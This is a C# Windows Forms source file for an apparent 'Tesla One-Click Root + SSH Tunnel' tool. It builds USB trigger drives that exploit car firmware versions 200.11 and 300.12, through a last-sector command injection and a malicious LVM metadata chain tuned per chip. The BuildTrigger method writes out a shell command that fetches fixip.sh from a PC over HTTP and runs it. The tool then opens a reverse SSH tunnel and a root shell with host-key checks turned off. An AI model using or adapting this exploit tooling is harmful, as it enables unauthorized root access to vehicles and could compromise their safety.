using System;
using System.Collections.Generic;
using System.Drawing;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Windows.Forms;

namespace TeslaRootSSH;

internal static class PageHome
{
    private static readonly List<DiskInfo> disks = new();
    private static readonly List<(string name, string ip, string mac)> nics = new();
    private static readonly List<(string name, string ip, string mac)> allIps = new();
    private static System.Windows.Forms.Timer? statusTimer;

    public static Control Build()
    {
        var root = new Panel { Dock = DockStyle.Fill, BackColor = Ui.Bg, AutoScroll = true };
        int y = 16;
        void Add(Control c) => root.Controls.Add(c);

        var h1 = Ui.H1("Tesla One-Click Root + SSH Tunnel"); h1.Location = new Point(20, y); Add(h1); y += 55;
        var sub = Ui.Sub1("One-click build of the USB trigger drive and start of HTTP + reverse SSH; once SSH connects, the car config table is read automatically and turned into editable switches."); sub.Location = new Point(20, y); Add(sub); y += 46;

        // Admin warning bar (writing the USB drive needs administrator rights)
        if (!ServiceMgr.IsAdmin())
        {
            var bar = new Panel { Location = new Point(20, y), Size = new Size(1040, 34), BackColor = Color.FromArgb(90, 60, 20) };
            var warn = new Label
            {
                Text = "⚠ Not running as administrator: writing the USB drive will fail. Click the button on the right to restart as administrator.",
                ForeColor = Color.FromArgb(255, 220, 150),
                AutoSize = false, Size = new Size(760, 34), Location = new Point(10, 8),
                TextAlign = ContentAlignment.MiddleLeft
            };
            var be = Ui.Btn("Restart as admin", 255); be.Location = new Point(880, 4);
            be.Click += (s, e) => { try { ServiceMgr.RelaunchElevated(); } catch (Exception ex) { MessageBox.Show("Elevation failed: " + ex.Message); } };
            bar.Controls.Add(warn); bar.Controls.Add(be);
            Add(bar); y += 63;
        }

        // Group 1: PC network
        var g1 = Ui.Group("1. PC network (car and PC must be on the same Wi-Fi)"); g1.Location = new Point(20, y); Add(g1); y += 37;
        var nl = Ui.Text("NIC"); nl.Location = new Point(24, y + 4); Add(nl);
        var nic = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 520, Location = new Point(90, y) }; Add(nic);
        var nr = Ui.Btn("Refresh", 119); nr.Location = new Point(625, y); Add(nr);
        var ninfo = Ui.Sub1("PC IP:,    MAC:,    (all IPs are tried automatically)"); ninfo.Location = new Point(24, y + 34); Add(ninfo);
        void LoadNic()
        {
            nic.Items.Clear(); nics.Clear(); allIps.Clear();
            foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                string ip = "", mac = "";
                foreach (var ua in ni.GetIPProperties().UnicastAddresses)
                    if (ua.Address.AddressFamily == AddressFamily.InterNetwork) { ip = ua.Address.ToString(); break; }
                if (ip == "") continue;
                var ba = ni.GetPhysicalAddress().GetAddressBytes();
                mac = string.Join(":", Array.ConvertAll(ba, b => b.ToString("x2")));
                var t = (ni.Name, ip, mac);
                allIps.Add(t);
                if (!ip.StartsWith("169.254")) { nics.Add(t); nic.Items.Add($"{ni.Name} | {ip} | {mac}"); }
            }
            if (nic.Items.Count > 0) nic.SelectedIndex = 0;
        }
        void UpdNic() { if (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) { var n = nics[nic.SelectedIndex]; ninfo.Text = $"PC IP: {n.ip}    MAC: {n.mac}    (all IPs are tried automatically)"; } }
        nic.SelectedIndexChanged += (s, e) => UpdNic();
        nr.Click += (s, e) => { LoadNic(); UpdNic(); };
        LoadNic(); UpdNic();
        y += 101;

        // Group 2: dedicated USB drive
        var g2 = Ui.Group("2. Cars on 200.11 and below - REMOVE_CMD drive (writes only the trailing N-2 sector, existing files are kept)"); g2.Location = new Point(20, y); Add(g2); y += 37;
        var dl = Ui.Text("USB"); dl.Location = new Point(24, y + 4); Add(dl);
        var disk = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 520, Location = new Point(90, y) }; Add(disk);
        var dr = Ui.Btn("Refresh USB", 142); dr.Location = new Point(625, y); Add(dr);
        var dinfo = Ui.Sub1("Target LBA =, (total sectors, - 2); writes only the last 512 bytes, files are kept"); dinfo.Location = new Point(24, y + 34); Add(dinfo);
        var bChk = Ui.Btn("Check sector", 142); bChk.Location = new Point(24, y + 60); Add(bChk);
        var bRes = Ui.Btn("Restore orig. sector", 204); bRes.Location = new Point(176, y + 60); Add(bRes);
        void LoadDisks()
        {
            disk.Items.Clear(); disks.Clear();
            foreach (var d in UsbDisk.List()) { disks.Add(d); disk.Items.Add(d.Label + (d.Removable ? "  [removable]" : "")); }
            if (disk.Items.Count == 0) { disk.Items.Add("(no physical disk detected)"); }
            else
            {
                // Prefer selecting a removable drive
                for (int i = 0; i < disks.Count; i++) if (disks[i].Removable) { disk.SelectedIndex = i; break; }
            }
            disk.SelectedIndex = 0;
        }
        void UpdDisk()
        {
            if (disk.SelectedIndex >= 0 && disk.SelectedIndex < disks.Count)
            {
                var d = disks[disk.SelectedIndex];
                string txt;
                if (UsbDisk.TryGeometry(d.Index, out long dl, out long bs, out long lba, out string gerr))
                    txt = $"Target LBA = {lba} (device has {dl / 512} 512B blocks, {bs}-byte sectors); writes only the last 512 bytes, files are kept";
                else
                    txt = $"Target LBA = {d.Lba} (WMI total sectors {d.Sectors} - 2, could not read device geometry: {gerr}); writes only the last 512 bytes, files are kept";
                dinfo.Text = txt;
            }
            else dinfo.Text = "Target LBA =, (total sectors, - 2); writes only the last 512 bytes, files are kept";
        }
        disk.SelectedIndexChanged += (s, e) => UpdDisk();
        dr.Click += (s, e) => { LoadDisks(); UpdDisk(); };
        DiskInfo? SelDisk() => (disk.SelectedIndex >= 0 && disk.SelectedIndex < disks.Count) ? disks[disk.SelectedIndex] : null;
        LoadDisks(); UpdDisk();
        y += 145;

        // Group 2b: 300.12 LVM trigger drive (whole-disk 128 MiB, wipes the USB drive)
        var g2b = Ui.Group("2b. 300.12 cars - LVM trigger drive (whole-disk 128 MiB, wipes the USB drive)"); g2b.Location = new Point(20, y); Add(g2b); y += 37;
        var lvmSub = Ui.Sub1("2026.26.300.12 cars use the LVM trigger chain (malicious PV metadata → LBA0 loader → LBA 131072 agent), "
                           + "a separate path from the 200.11 REMOVE_CMD last-sector chain above: a USB drive can only be one or the other (once the whole disk is recognized as LVM2_member it is no longer isw_raid_member). "
                           + "Writing the whole-disk 128 MiB image wipes the drive's existing files (dedicated drive, ≥ 128 MiB).");
        lvmSub.Location = new Point(24, y); lvmSub.MaximumSize = new Size(1180, 0); Add(lvmSub); y += 100;
        var bLvm = Ui.Primary("Build 300.12 LVM trigger drive (whole-disk)", 408); bLvm.Location = new Point(24, y); Add(bLvm);
        var bLvmChk = Ui.Btn("Check LVM drive", 187); bLvmChk.Location = new Point(444, y); Add(bLvmChk);
        var lvmInfo = Ui.Sub1("REV_HOSTS in the image uses the NIC IP selected above (rebuild after changing Wi-Fi)"); lvmInfo.Location = new Point(644, y + 7); Add(lvmInfo);
        y += 58;
        // Chip: AMD (Ryzen) and Atom (Intel MCU2) have different lvm2 heap layouts, so the pe tuning in the metadata differs
        var lvmChipLbl = Ui.Sub1("Car chip"); lvmChipLbl.Location = new Point(24, y + 7); Add(lvmChipLbl);
        var lvmChip = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 230, Location = new Point(110, y) }; Add(lvmChip);
        lvmChip.Items.Add("AMD (Ryzen - infoz)");
        lvmChip.Items.Add("Atom (Intel MCU2 - ice)");
        lvmChip.SelectedIndex = 0;
        var lvmChipHint = Ui.Sub1("Wrong chip = pvscan exits after reading the metadata (loader never runs)"); lvmChipHint.Location = new Point(355, y + 7); Add(lvmChipHint);
        y += 49;
        // Agent: SSH reverse-connect (default) / sector mailbox (no network; 10 seconds in the car, then back to the PC to see the result)
        var lvmAgentLbl = Ui.Sub1("Agent"); lvmAgentLbl.Location = new Point(24, y + 7); Add(lvmAgentLbl);
        var lvmAgent = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 520, Location = new Point(110, y) }; Add(lvmAgent);
        lvmAgent.Items.Add("SSH reverse-connect (needs local HTTP 8000 + 2222)");
        lvmAgent.Items.Add("Sector mailbox (pre-embedded id; uname -a, no network)");
        lvmAgent.Items.Add("Sector mailbox + pre-embedded trigger command (fetches fixip.sh)");
        lvmAgent.SelectedIndex = 0;
        var lvmAgentHint = Ui.Sub1("Mailbox version: 10 seconds in the car → back to the PC → \"Check LVM drive\" to see the output area"); lvmAgentHint.Location = new Point(645, y + 7); Add(lvmAgentHint);
        y += 63;

        // Group 3: one-click actions
        var g3 = Ui.Group("3. One-click actions"); g3.Location = new Point(20, y); Add(g3); y += 37;
        var bMake = Ui.Primary("One-click USB build + start SSH", 357); bMake.Location = new Point(24, y); Add(bMake);
        var bSsh = Ui.Btn("Start SSH tunnel only", 221); bSsh.Location = new Point(394, y); Add(bSsh);
        var bRoot = Ui.Btn("Open Root SSH", 204); bRoot.Location = new Point(628, y); Add(bRoot);
        var bStat = Ui.Btn("Check status", 163); bStat.Location = new Point(845, y); Add(bStat);
        var bDbg = Ui.Btn("Debug log", 187); bDbg.Location = new Point(1020, y); Add(bDbg);
        y += 58;
        var bStop = Ui.Btn("Stop backend services", 187); bStop.Location = new Point(24, y); Add(bStop);
        var status = Ui.Sub1(StatusText()); status.Location = new Point(224, y + 7); Add(status);
        y += 60;
        var logLbl = Ui.Sub1("Log (if \"Car tunnel 2200\" stays disconnected, click \"Debug log\" above to see whether the car fetched fixip.sh / reverse-connected to 2222)"); logLbl.Location = new Point(24, y); Add(logLbl); y += 29;
        var log = new TextBox
        {
            Multiline = true, ReadOnly = true, ScrollBars = ScrollBars.Vertical,
            Location = new Point(24, y), Width = 1180, Height = 200,
            BackColor = Color.FromArgb(20, 20, 22), ForeColor = Color.Gainsboro,
            Font = new Font("Consolas", 9F), BorderStyle = BorderStyle.FixedSingle
        }; Add(log);
        void Log(string t) => log.AppendText($"[{DateTime.Now:HH:mm:ss}] {t}\r\n");
        void LogDiag() { foreach (var ln in ServiceMgr.DiagSummary().Split('\n')) { var s = ln.TrimEnd('\r'); if (s.Trim().Length > 0) Log(s); } }
        y += 313;
        var usage = Ui.Sub1("Pick the path by firmware first: car Software → version is 2026.26.200.11 or below → use sections 2 + 3, \"One-click USB build + start SSH\" (last sector only, drive not wiped); "
                          + "2026.26.300.12 → use section 2b (whole-disk write, wipes the USB drive; leave it in the car 5-10 seconds before removing). The two chains are mutually exclusive: when the whole disk is recognized as LVM2_member, REMOVE_CMD will not trigger, and vice versa. "
                          + "PC and car must be on the same mutually reachable Wi-Fi; rebuild after changing Wi-Fi / IP.");
        usage.Location = new Point(20, y); usage.MaximumSize = new Size(1180, 0); Add(usage);

        void RefreshStatus() { status.Text = StatusText(); }
        bStat.Click += (s, e) => { RefreshStatus(); Log("Status: " + status.Text); LogDiag(); };
        bDbg.Click += (s, e) => DebugLog.Show(bDbg.FindForm()!);
        bSsh.Click += (s, e) =>
        {
            string sip = "", smac = "";
            if (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) { sip = nics[nic.SelectedIndex].ip; smac = nics[nic.SelectedIndex].mac; }
            ServiceMgr.Start(out var m, sip, smac); Log(m); LogDiag(); RefreshStatus();
        };
        bStop.Click += (s, e) => { ServiceMgr.Stop(); Log("Backend services stopped"); RefreshStatus(); };
        bMake.Click += (s, e) =>
        {
            var d = SelDisk();
            if (d == null) { Log("⚠️ Select a USB drive first"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ Writing the drive needs administrator rights: close the app, right-click and \"Run as administrator\", then retry."); MessageBox.Show("Writing the USB drive needs administrator rights; right-click this app and choose \"Run as administrator\".", "Tesla Root SSH"); return; }
            var ip = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].ip : "";
            var nmac = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].mac : "";
            if (ip == "") { Log("⚠️ No PC IP detected"); return; }
            ServiceMgr.Start(out var sm, ip, nmac); Log(sm); LogDiag();
            Log($"Writing PhysicalDrive{d.Index} (LBA {d.Lba}), last 512 bytes only...");
            try
            {
                var cmd = BuildTrigger(ip);
                var r = UsbDisk.Write(d.Index, cmd);
                Log(r.Msg + (r.Ok ? "" : ""));
                if (r.Ok) MessageBox.Show("Build succeeded! Only the last 512 bytes were written; the USB drive was not wiped.\nPlug it into the car USB port, wait 3-5 seconds, then remove it.", "Tesla Root SSH");
                UpdDisk();
            }
            catch (Exception ex) { Log("Drive write error: " + ex.Message); }
            RefreshStatus();
        };
        bChk.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("Select a USB drive first"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ Checking the sector needs administrator rights"); return; }
            var r = UsbDisk.Inspect(d.Index);
            Log($"Sector check: {r.Msg} (LBA {r.Lba}, {r.BytesPerSector}-byte sectors)");
            if (r.Sector != null) Log("  First 64 bytes: " + BitConverter.ToString(r.Sector, 0, 64).Replace("-", " "));
        };
        bRes.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("Select a USB drive first"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ Restore needs administrator rights"); return; }
            var r = UsbDisk.Restore(d.Index); Log(r.Msg);
        };
        bLvm.Click += (s, e) =>
        {
            var d = SelDisk();
            if (d == null) { Log("⚠️ Select a USB drive first"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ Writing the drive needs administrator rights: close the app, right-click and \"Run as administrator\", then retry."); MessageBox.Show("Writing the USB drive needs administrator rights; right-click this app and choose \"Run as administrator\".", "Tesla Root SSH"); return; }
            var ip = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].ip : "";
            if (ip == "") { Log("⚠️ No PC IP detected"); return; }
            var ok = MessageBox.Show($"This writes a whole-disk 128 MiB image to PhysicalDrive{d.Index} and wipes all existing data on the USB drive.\n\nContinue?", "Tesla Root SSH", MessageBoxButtons.OKCancel, MessageBoxIcon.Warning);
            if (ok != DialogResult.OK) { Log("LVM drive write cancelled"); return; }
            Log($"Generating the 128 MiB LVM image (REV_HOSTS={ip})...");
            // REV_HOSTS: the selected NIC IP first, then the other private IPs (same merge order as make_fixip)
            var ips = new List<string> { ip };
            foreach (var n in nics) if (!ips.Contains(n.ip)) ips.Add(n.ip);
            var chipArg = lvmChip.SelectedIndex == 1 ? "atom" : "amd";
            var agentArg = lvmAgent.SelectedIndex == 1 ? " --agent sector"
                         : (lvmAgent.SelectedIndex == 2 ? " --agent sector --trigger" : "");
            var (rc, o) = Backend.RunPython("lvm_usb.py", $"--build --ips \"{string.Join(" ", ips)}\" --port 2222 --chip {chipArg}{agentArg}");
            if (rc != 0 || !o.Contains("\"ok\": true"))
            {
                Log("❌ Failed to generate the LVM image: " + o.Trim());
                return;
            }
            Log("Image generated; starting the whole-disk write...");
            try
            {
                var image = System.IO.File.ReadAllBytes(LvmDisk.ImagePath);
                var r = LvmDisk.Write(d.Index, image);
                Log(r.Msg);
                if (r.Ok) MessageBox.Show("Build succeeded! Wrote the whole-disk 128 MiB LVM image (wipes the USB drive).\nPlug it into the car USB port, wait 5-10 seconds, then remove it."
                    + (agentArg.Length > 0 ? "\nSector-mailbox mode: after 10 seconds in the car, bring it back to the PC and click \"Check LVM drive\" to see whether the output area contains uid=0(root)." : ""), "Tesla Root SSH");
                UpdDisk();
            }
            catch (Exception ex) { Log("LVM drive write error: " + ex.Message); }
        };
        bLvmChk.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("Select a USB drive first"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ Checking the LVM drive needs administrator rights"); return; }
            var r = LvmDisk.Inspect(d.Index);
            Log($"LVM drive check: {r.Msg}");
        };
        bRoot.Click += (s, e) => OpenRootSsh(Log);

        statusTimer?.Stop();
        statusTimer = new System.Windows.Forms.Timer { Interval = 2000 };
        statusTimer.Tick += (s, e) => RefreshStatus();
        statusTimer.Start();

        return root;
    }

    private static string StatusText()
    {
        // One netstat call for all ports (previously three PortUp calls, spawning 3 cmd processes every 2 seconds, all substring-matched)
        var ps = ServiceMgr.ListeningPorts();
        bool h = ps.Contains(8000), s = ps.Contains(2222), t = ps.Contains(2200);
        return $"HTTP 8000: {(h ? "ok" : "not started")}   |   Reverse SSH 2222: {(s ? "ok" : "not started")}   |   Car tunnel 2200: {(t ? "connected" : "not connected")}";
    }

    private static string BuildTrigger(string ip)
    {
        string ips = ip;
        return "/bin/sh -c 'for H in " + ips + "; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'";
    }

    private static void OpenRootSsh(Action<string> log)
    {
        var key = Backend.TeslaKey;
        var cmd = $"ssh -i \"{key}\" -p 2200 -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL root@127.0.0.1";
        try
        {
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = "/k " + cmd,
                UseShellExecute = true
            });
            log("Opened the Root SSH terminal (make sure the tunnel is connected first)");
        }
        catch (Exception ex) { log("Failed to open SSH: " + ex.Message); }
    }
}
